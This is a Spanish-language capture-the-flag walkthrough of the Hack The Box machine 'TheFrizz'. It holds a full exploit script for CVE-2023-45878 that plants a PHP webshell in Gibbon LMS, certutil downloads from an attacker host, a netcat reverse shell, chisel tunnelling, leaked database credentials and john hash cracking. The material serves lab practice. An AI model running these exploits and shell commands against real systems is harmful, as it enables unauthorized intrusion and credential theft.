---
hidden: true
icon: microsoft
---

# TheFrizz

{% embed url="https://app.hackthebox.com/machines/thefrizz" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

## Reconnaissance&#x20;

espace de travail&#x20;

```bash
mkdir {nmap, content,script,exploit}

ping -c 1 10.129.232.168
```

<figure><img src="../../.gitbook/assets/image.png" alt=""><figcaption></figcaption></figure>

scan nmap&#x20;

```bash
nmap -p- --open -sS --min-rate 5000 -Pn -vvv 10.129.232.168 -oG allPorts
```

ports&#x20;

> 22,53,80,88,135,139,389,445,464,593,636,3268,3269,9389,49664,49667,49670,50384,50388,50398

<figure><img src="../../.gitbook/assets/image (1).png" alt=""><figcaption></figcaption></figure>

scan version ports

{% code overflow="wrap" %}
```bash
nmap -sCV -p22,53,80,88,135,139,389,445,464,593,636,3268,3269,9389,49664,49667,49670,50384,50388,50398 10.129.232.168 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2).png" alt=""><figcaption></figcaption></figure>

ponemos en el etc hosts el dominio

{% code overflow="wrap" %}
```bash
echo '10.129.232.168 frizz.htb frizzdc.frizz.htb' >> /etc/hosts
```
{% endcode %}

pueryto 80 hay este subdominio frizzdc.frizz.htb

<figure><img src="../../.gitbook/assets/image (3).png" alt=""><figcaption></figcaption></figure>

hay un aprrado login con esto Powered by [Gibbon](https://gibbonedu.org) v25.0.00

<figure><img src="../../.gitbook/assets/image (5).png" alt=""><figcaption></figcaption></figure>

vemos que esta version es vulnerale a LMS arbitrary file write usamos este script&#x20;

{% code overflow="wrap" %}
```python
#!/usr/bin/python3
# CVE-2023-45878
# Gibbon LMS <= 25.0.1 allows arbitrary file write because the
# rubrics_visualise_saveAjax.php does not require authentication. The endpoint
# accepts the img, path, and gibbonPersonID parameters. The img parameter is
# expected to be a bas64 encoded image. If the path parameter is set, the
# defined path is used as the destination folder, concatenated with the
# absolute path of the installation directory. The content of the img parameter
# is base64 decoded and written to the defined file path. This allows creation
# of PHP files that permit unauthenticated Remove Code Execution (RCE).
#
# References: 
# https://herolab.usd.de/security-advisories/usd-2023-0025/
# https://nvd.nist.gov/vuln/detail/CVE-2023-45878
#
# This script will attempt to perform an arbitrary write to upload 
# a PHP webshell and then present user with an `interactive`` command prompt.

import requests, sys, base64, random, string

if len(sys.argv) != 2:
    print(f'Usage: python3 {sys.argv[0]} url')
    print(f'Example: python3 {sys.argv[0]} http://example.com')
    sys.exit(1)

# Upload the php webshell and return the filename
def upload_payload(url: string) -> string:
    payload = f'''<?php echo system($_GET['cmd'] . ' 2>&1');?>'''
    encoded_payload = base64.b64encode(payload.encode('utf-8')).decode('utf-8')
    file_name = ''.join(random.choices(string.ascii_letters, k=4))
    route = '/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php'
    data = {'img': f'image/png;{file_name},{encoded_payload}', 
        'path':f'{file_name}.php', 
        'gibbonPersonID':'0000000001'}
    req = requests.post(url+route,data=data)
    if req.status_code != 200:
        print(f'[-] Failed to upload web shell to {url+route}')
        sys.exit()
    
    print(f'[+] Successfully uploaded web shell to {url}/Gibbons-LMS/{file_name}.php')
    return file_name

url = sys.argv[1]
file_name = upload_payload(url)

print(f"[*] Here's your shell:")

while (True):
    cmd = input(f'{file_name}.php?cmd=> ')
    if cmd.rstrip('\n') == 'exit':
        print('Exiting...')
        sys.exit()
    response = requests.get(url+f'/Gibbon-LMS/{file_name}.php?cmd={cmd}')
    if len(response.text) != 0:
        if '404 Not Found' in response.text:
            print('[-] Server appears to have performed cleanup and payload is gone, re-establishing web shell.')
            file_name = upload_payload(url)
            print('[*] Resubmitting your command.')
            response = requests.get(url+f'/Gibbon-LMS/{file_name}.php?cmd={cmd}')
        
        print(response.text)
    else: print('[-] Something went wrong! :(')
```
{% endcode %}

y lo executamos

{% code overflow="wrap" %}
```bash
python3 exploit.py http://frizzdc.frizz.htb    
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (6).png" alt=""><figcaption></figcaption></figure>

y nos crea una shell aqui

{% code overflow="wrap" %}
```bash
http://frizzdc.frizz.htb/Gibbons-LMS/FUOV.php
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (7).png" alt=""><figcaption></figcaption></figure>

vamos a executarnos una revershell nos vamos a poner&#x20;

vamos a trasladasr el nc.exe

primero creamos una carpeta temp

{% code overflow="wrap" %}
```bash
dir c:\

mkdir c:\temp
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (8).png" alt=""><figcaption></figcaption></figure>

nos vamos a tranfeirr&#x20;

{% code overflow="wrap" %}
```bash
locate nc.exe
cp /opt/lists/seclists/Web-Shells/FuzzDB/nc.exe .
```
{% endcode %}

y lo descargamos

{% code overflow="wrap" %}
```bash
certutil -urlcache -split -f "http://10.10.15.2:8081/nc.exe" "C:\Temp\nc.exe"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (9).png" alt=""><figcaption></figcaption></figure>

y nos ponmeos en ecuha en el puerto 4444

{% code overflow="wrap" %}
```bash
rlwrap nc -lvnp 4444
```
{% endcode %}

y execytamnis yba reverse shell

{% code overflow="wrap" %}
```bash
C:\temp\nc.exe -e cmd 10.10.15.2 4444
```
{% endcode %}

y conseugmos la shell

<figure><img src="../../.gitbook/assets/image (10).png" alt=""><figcaption></figcaption></figure>

en el servidor tenemos creds en el config.php

{% code overflow="wrap" %}
```bash
$databaseServer = 'localhost';
$databaseUsername = 'MrGibbonsDB';
$databasePassword = 'MisterGibbs!Parrot!?1';
$databaseName = 'gibbon';
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (11).png" alt=""><figcaption></figcaption></figure>

vamos a listar los puertos y vmeos que es mysql

{% code overflow="wrap" %}
```powershell
Get-NetTCPConnection | Where-Object State -Eq 'Listen'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (12).png" alt=""><figcaption></figcaption></figure>

vamos a trasnprotar el chisel

{% code overflow="wrap" %}
```bash
certutil -urlcache -split -f "http://10.10.15.2:8081/chisel.exe" "C:\Temp\chisel.exe"
```
{% endcode %}

y nos ponemos en escuha puerto 9999&#x20;

{% code overflow="wrap" %}
```bash
chisel server -p 9999 --socks5 --reverse
```
{% endcode %}

y desde windows

{% code overflow="wrap" %}
```bash
chisel.exe client 10.10.15.2:9999 R:1234:127.0.0.1:3306
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (13).png" alt=""><figcaption></figcaption></figure>

y nos conectmoas

{% code overflow="wrap" %}
```bash
mysql -h "127.0.0.1" -P "1234" -u "MrGibbonsDB" -p
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (14).png" alt=""><figcaption></figcaption></figure>

y vemos que hay la db gibbon

{% code overflow="wrap" %}
```bash
use gibbon;
show tables;
```
{% endcode %}

hay 191 tablas

<figure><img src="../../.gitbook/assets/image (15).png" alt=""><figcaption></figcaption></figure>

vamos a enumerar la tabla que contieneede users

{% code overflow="wrap" %}
```bash
select username,passwordStrong,passwordStrongSalt from gibbonPerson;
```
{% endcode %}

y consegumos el hash del usuario y con salt&#x20;

| username  | passwordStrong                                                   | passwordStrongSalt     |
| --------- | ---------------------------------------------------------------- | ---------------------- |
| f.frizzle | 067f746faca44f170c6cd9d7c4bdac6bc342c608687733f80ff784242b0b0c03 | /aACFhikmNopqrRTVz2489 |

vamos a hacer brute force

{% code overflow="wrap" %}
```bash
$dynamic_61$067f746faca44f170c6cd9d7c4bdac6bc342c608687733f80ff784242b0b0c03$/aACFhikmNopqrRTVz2489
```
{% endcode %}

y con john

{% code overflow="wrap" %}
```bash
john --format=dynamic_61 --wordlist=/usr/share/wordlists/rockyou.txt hash
```
{% endcode %}

y tenemos la contraseña&#x20;

* Jenni\_Luvs\_Magic23

<figure><img src="../../.gitbook/assets/image (16).png" alt=""><figcaption></figcaption></figure>

nos conectmoas vemos que por smb no va

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.168 -u 'f.frizzle' -p 'Jenni_Luvs_Magic23'
```
{% endcode %}

pero si ponemos -k si va por kerberos

{% code overflow="wrap" %}
```bash
faketime "$(rdate -n 10.129.232.168 -p | awk '{print $2, $3, $4}' | date -f - "+%Y-%m-%d %H:%M:%S")" zsh
nxc smb 10.129.232.168 -u 'f.frizzle' -p 'Jenni_Luvs_Magic23' -k
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2786).png" alt=""><figcaption></figcaption></figure>
